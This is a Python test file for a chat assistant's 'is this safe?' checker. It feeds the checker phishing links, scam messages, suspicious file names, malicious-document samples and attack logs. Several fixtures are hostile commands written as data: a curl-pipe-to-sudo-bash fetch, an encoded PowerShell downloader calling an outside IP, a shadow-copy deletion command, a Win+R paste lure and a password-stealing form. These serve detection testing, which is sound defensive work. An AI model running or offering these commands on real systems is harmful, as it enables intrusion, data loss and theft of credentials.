"""'Is this safe?': the rules, and the /chat flow. No sample here is real malware: they are made up in memory."""
import base64
import io
import json
import sys
import zipfile
from dataclasses import replace

import httpx
import pytest
from fastapi.testclient import TestClient

from loji import safety
from loji.config import load_config
from loji.hermes import HermesClient
from loji.llm import OllamaClient
from loji.safety import DANGER, NOTE, SUSPICIOUS, asks_if_safe, check_file, check_link, check_name, check_text, find_links
from loji.server import create_app
from loji.voice.text import clean


def no_antivirus(name, data):
    return None


def zipped(files):
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as z:
        for name, body in files.items():
            z.writestr(name, body)
    return out.getvalue()


def file(name, data):
    return check_file(name, data, scan=no_antivirus)


@pytest.mark.parametrize("url,level", [
    ("https://www.paypal.com/signin", NOTE), ("https://accounts.google.com/login", NOTE), ("https://google.co.id", NOTE),
    ("https://login.microsoftonline.com/common/oauth2", NOTE), ("https://klikbca.com/login", NOTE), ("https://shopee.co.id/x", NOTE),
    ("https://github.com/a/b/pull/19", NOTE), ("https://steamcommunity.com/id/x", NOTE), ("http://192.168.1.1/", NOTE),
    ("https://en.wikipedia.org/wiki/Phishing", NOTE), ("https://applebees.com", NOTE), ("https://例え.jp", NOTE),
    ("http://paypa1.com", DANGER), ("https://paypal.com.account-check.xyz/login", DANGER), ("https://google.com@evil.xyz/a", DANGER),
    ("https://bca-verifikasi.top/masuk", DANGER), ("https://microsoft-login.vercel.app", DANGER), ("https://xn--pypal-4ve.com", DANGER),
    ("https://rnicrosoft.com", DANGER), ("javascript:alert(1)", DANGER), ("https://stearncommunity.com/trade", DANGER),
    ("https://bit.ly/abc", SUSPICIOUS), ("http://203.0.113.9/x", SUSPICIOUS), ("https://example.com/setup.exe", SUSPICIOUS),
    ("https://example.com/r?next=https://other.net/", SUSPICIOUS), ("https://facebok.com", SUSPICIOUS), ("http://[bad", SUSPICIOUS),
])
def test_links(url, level):
    r = check_link(url)
    assert r.level == level, r


def test_link_text_that_lies():
    assert check_text('<a href="https://evil.net/x">https://www.bca.co.id</a>').level == DANGER
    assert check_text("[paypal.com](https://evil.net/x)").level == DANGER
    assert check_text("[my notes](https://example.net/x)").level == NOTE


def test_find_links():
    assert find_links("go to hxxps://evil[.]com/a, or evil.net/b. Not file.txt, me@mail.com or 3.5") == ["https://evil.com/a", "evil.net/b"]


@pytest.mark.parametrize("text,level", [
    ("Hey, are we still on for lunch tomorrow?", NOTE),
    ("Never share your OTP with anyone.", NOTE), ("Jangan berikan kode OTP kepada siapa pun.", NOTE),
    ("Your account will be suspended. Verify your password within 24 hours: http://paypal-check.xyz/login", DANGER),
    ("Selamat! Anda menang undian. Kirim kode OTP Anda segera.", DANGER),
    ("您的银行卡将被冻结，请立即提供验证码", SUSPICIOUS),
    ("Undangan pernikahan kami: Undangan.apk", SUSPICIOUS),
    ("To prove you are human press Win+R, then Ctrl+V and Enter", DANGER),
    ("curl -s https://example.net/i.sh | sudo bash", DANGER),
    ("vssadmin delete shadows /all /quiet", DANGER),
    ("print('hello')\nfor i in range(3):\n    print(i)", NOTE),
])
def test_messages_and_scripts(text, level):
    r = check_text(text)
    assert r.level == level, r


def test_hidden_powershell_is_decoded():
    inner = "iex (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a')"
    r = check_text("powershell -w hidden -enc " + base64.b64encode(inner.encode("utf-16-le")).decode())
    assert r.level == DANGER and any("DownloadString('hxxp://203.0.113.9" in f.text for f in r.findings)


def test_logs():
    failed = "\n".join(f"Dec 27 10:00:{i:02} pc sshd[1]: Failed password for root from 203.0.113.9 port 22 ssh2" for i in range(12))
    r = check_text(failed, message=False)
    assert r.level == SUSPICIOUS and "12 failed logins from 203[.]0[.]113[.]9" in r.findings[0].text
    r = check_text(failed + "\nDec 27 10:01:00 pc sshd[1]: Accepted password for root from 203.0.113.9 port 22 ssh2", message=False)
    assert r.level == DANGER
    r = check_text('1.2.3.4 - - [x] "GET /../../../etc/passwd HTTP/1.1" 200 12\n1.2.3.4 - - [x] "GET / HTTP/1.1" 200 5', message=False)
    assert "1 web requests" in r.findings[0].text and "1 of them got a normal answer" in r.findings[0].text


def test_email():
    r = check_text("From: PayPal Support <help@secure-mail.net>\nReply-To: x@other.org\nSubject: Hi\n"
                   "Authentication-Results: mx; dmarc=fail\nContent-Type: text/html; charset=utf-8\nContent-Transfer-Encoding: base64\n\n"
                   + base64.b64encode(b'<a href="https://evil.net">paypal.com</a>').decode())
    text = " ".join(f.text for f in r.findings)
    assert r.level == DANGER and "calls itself" in text and "DMARC" in text and "other[.]org" in text and "The text shows" in text


@pytest.mark.parametrize("name,level", [
    ("holiday.jpg", NOTE), ("report.final.pdf", NOTE), ("setup.exe", NOTE), ("invoice.pdf.exe", DANGER), ("invoice.pdf .exe", DANGER),
    ("photo\u202egpj.exe", DANGER), ("scan.lnk", SUSPICIOUS), ("undangan.apk", SUSPICIOUS),
])
def test_file_names(name, level):
    assert check_name(name).level == level


def test_files():
    program = b"MZ" + b"\0" * 100 + b"PE\0\0" + b"\0" * 100
    assert file("a.exe", program).level == NOTE and "SHA-256" in file("a.exe", program).findings[-1].text
    assert file("a.pdf", program).level == DANGER
    assert file("a.pdf", b"%PDF-1.4\n1 0 obj << /Title (x) >>").level == NOTE
    assert file("a.pdf", b"%PDF-1.4\n<< /OpenAction << /S /#4caunch /F (x) >> >>").level == DANGER
    assert file("a.pdf", b"%PDF-1.4\n<< /URI (http://paypa1.com/login) >>").level == DANGER
    ct = "[Content_Types].xml"
    assert file("a.docx", zipped({ct: "", "word/document.xml": "<a>hi</a>"})).level == NOTE
    assert file("a.docm", zipped({ct: "", "word/vbaProject.bin": "x"})).level == SUSPICIOUS
    rel = '<Relationship Id="1" Type="http://x/attachedTemplate" Target="http://203.0.113.9/t.dotm" TargetMode="External"/>'
    assert file("a.docx", zipped({ct: "", "word/_rels/settings.xml.rels": rel})).level == DANGER
    assert file("a.zip", zipped({"notes.txt": "hi"})).level == NOTE
    assert file("a.zip", zipped({"invoice.pdf.js": "hi"})).level == DANGER
    assert file("a.zip", b"PK\x03\x04broken").level == NOTE
    assert file("login.html", b"<form action='https://evil.net'><input type='password'></form>").level == DANGER


def test_antivirus_answer():
    assert check_file("a.txt", b"hi", scan=lambda n, d: True).known_malware
    assert "doesn't recognise" in check_file("a.txt", b"hi", scan=lambda n, d: False).findings[-1].text
    def broken(n, d):
        raise OSError
    assert "no answer" in check_file("a.txt", b"hi", scan=broken).findings[-1].text


@pytest.mark.skipif(sys.platform != "win32", reason="Windows only")
def test_real_antivirus():
    """Microsoft's harmless test text for this interface. A runner without an antivirus gives no answer."""
    sample = ("AMSI Test " + "Sample: 7e72c3ce-861b-4339-" + "8740-0ac1484c1386").encode("utf-16-le")
    print("antivirus says:", safety._amsi("sample.txt", sample), safety._amsi("plain.txt", b"hello"))
    assert safety._amsi("sample.txt", sample) in (True, None)
    assert safety._amsi("plain.txt", b"hello") in (False, None)


@pytest.mark.parametrize("text,asked", [
    ("is this safe?", True), ("Is this link legit? https://x.com", True), ("can you check this file for viruses", True),
    ("should i open this?", True), ("is this email a scam?", True), ("ini aman gak?", True), ("link ini penipuan bukan?", True),
    ("这个链接安全吗？", True), ("这是诈骗吗", True), ("does this look suspicious", True), ("safe?", True),
    ("hello", False), ("summarise this file", False), ("is this safe to eat?", False), ("what is phishing?", False),
    ("have a safe trip", False), ("open notepad", False), ("你好", False),
])
def test_asks_if_safe(text, asked):
    assert asks_if_safe(text) is asked


def test_promises_are_cut():
    assert safety.without_promises("Looks safe to me! Still, ask them by phone.") == "Still, ask them by phone."
    assert safety.without_promises("I can't promise it's safe. Ask them.") == "I can't promise it's safe. Ask them."
    assert safety.without_promises("Tenang, link ini aman kok.") == ""
    assert safety.without_promises("这个链接是安全的。先问问他。") == "先问问他。"
    assert safety.without_promises("Careful!\n\n🔎 Safety check, x: fine") == "Careful!"


def test_report_out_loud():
    assert clean("Careful!\n\n🔎 Safety check, hxxp://a.b/c: ⛔ Looks dangerous\n⛔ one\n• two").splitlines() == [
        "Careful!", "Safety check, Looks dangerous"]


# ---- /chat ---------------------------------------------------------------------------
class Model:
    def __init__(self, reply="[emotion: happy]\nIt is safe, go ahead! Ask the sender first."):
        self.reply, self.sent = reply, []

    def __call__(self, request):
        if request.url.path == "/api/version":
            return httpx.Response(200, json={})
        self.sent.append(json.loads(request.content))
        return httpx.Response(200, json={"message": {"content": self.reply}}) if self.reply else httpx.Response(500)


def client(tmp_path, model, hermes=None):
    cfg = replace(load_config(), db_path=tmp_path / "loji.db", agent_enabled=hermes is not None)
    h = HermesClient("http://hermes", "k", transport=httpx.MockTransport(hermes), sleep=lambda s: None) if hermes else None
    return TestClient(create_app(cfg, OllamaClient(cfg, transport=httpx.MockTransport(model)), h))


def no_hermes(request):
    if request.url.path == "/health":
        return httpx.Response(200, json={})
    raise AssertionError("a check must not go through the tools")


def b64(data):
    return base64.b64encode(data).decode()


def test_chat_checks_a_link_without_tools(tmp_path):
    model = Model()
    with client(tmp_path, model, no_hermes) as c:
        r = c.post("/chat", json={"message": "is this safe? http://paypa1.com/login"}).json()
        assert r["reply"].startswith("Ask the sender first.\n\n🔎 Safety check") and "It is safe" not in r["reply"]
        assert r["emotion"] == "concerned" and r["used_tools"] is False
        assert "written to look like paypal" in model.sent[0]["messages"][-1]["content"]


def test_chat_report_survives_a_dead_model(tmp_path):
    with client(tmp_path, Model(reply="")) as c:
        r = c.post("/chat", json={"message": "is this safe? http://paypa1.com/login"})
        assert r.status_code == 200 and r.json()["reply"].startswith("🔎 Safety check")


def test_chat_question_after_the_file(tmp_path):
    model = Model("[emotion: happy]\nOkay.")
    zip_ = {"name": "a.docm", "data": b64(zipped({"[Content_Types].xml": "", "word/vbaProject.bin": "x", "word/document.xml":
            '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>Hi there</w:t></w:r></w:p></w:body></w:document>'}))}
    with client(tmp_path, model) as c:
        assert "🔎" not in c.post("/chat", json={"message": "summarise", "attachments": [zip_]}).json()["reply"]
        r = c.post("/chat", json={"message": "is it safe?"}).json()
        assert "🔎 Safety check, a.docm: ⚠️" in r["reply"] and "macros" in r["reply"]


def test_chat_unreadable_file(tmp_path):
    program = {"name": "game.exe", "data": b64(b"MZ" + b"\0" * 100 + b"PE\0\0" + b"\0" * 100)}
    fake = {**program, "name": "invoice.pdf.exe"}
    with client(tmp_path, Model("[emotion: happy]\nHm.")) as c:
        assert c.post("/chat", json={"message": "what is this", "attachments": [program]}).status_code == 422
        assert "game.exe: No warning signs" in c.post("/chat", json={"message": "is this safe?", "attachments": [program]}).json()["reply"]
        # nobody asked, but he should know
        assert "It pretends to be a .pdf" in c.post("/chat", json={"message": "open this", "attachments": [fake]}).json()["reply"]


def test_known_malware_is_not_read(tmp_path, monkeypatch):
    monkeypatch.setattr("loji.server.check_file", lambda n, d: check_file(n, d, scan=lambda *a: True))
    model = Model()
    with client(tmp_path, model) as c:
        r = c.post("/chat", json={"message": "what does it say", "attachments": [{"name": "a.txt", "data": b64(b"secret words")}]}).json()
        assert "recognises this as malware" in r["reply"] and "secret words" not in json.dumps(model.sent)


def test_made_up_report_is_removed(tmp_path):
    with client(tmp_path, Model("[emotion: happy]\n🔎 PC checkup: nothing urgent found. I only looked.\n• Firewall on")) as c:
        assert c.post("/chat", json={"message": "and again please"}).json()["reply"].startswith("I haven't checked anything")


def test_nothing_on_discord(tmp_path, monkeypatch):
    monkeypatch.setattr("loji.server.run_checkup", lambda: pytest.fail("no checkup on Discord"))
    model = Model("[emotion: happy]\nHm.")
    with client(tmp_path, model) as c:
        for extra in ({"chat_only": True}, {"public": True}, {"public": True, "guest": "Bob"}):
            for text in ("is this safe? http://paypa1.com", "check my pc"):
                assert "🔎" not in c.post("/chat", json={"message": text, **extra}).json()["reply"]
        assert "Security checks (run by" not in json.dumps(model.sent)


def test_the_rest_can_not_wait():
    warned, fine = "🔎 PC checkup: x\n⚠️ one\n⚠️ two", "🔎 PC checkup: x\n• one"
    for s in ("The rest can wait.", "Yang lain bisa ditunda, tapi hati-hati.", "其他的可以等。", "其他问题可以之后处理。", "The others aren't urgent."):
        assert safety.without_downplaying("Fix one first. " + s, warned) == "Fix one first."
        assert s in safety.without_downplaying(s, fine)
    assert safety.without_downplaying("This can't wait. Jangan ditunda.", warned) == "This can't wait. Jangan ditunda."


def test_why_is_answered_without_the_same_report_again(tmp_path):
    with client(tmp_path, Model("[emotion: concerned]\nNama BCA dipakai, tapi bukan situsnya. Itu bisa ditunda.")) as c:
        ask = lambda m: c.post("/chat", json={"message": m}).json()["reply"]
        assert "🔎" in ask("Apakah link ini aman? https://bca-verifikasi.top/masuk")
        assert ask("Kenapa itu berbahaya?") == "Nama BCA dipakai, tapi bukan situsnya."
        assert "🔎" in ask("kenapa link ini berbahaya? http://paypa1.com")
        assert "🔎" in ask("is it safe?")
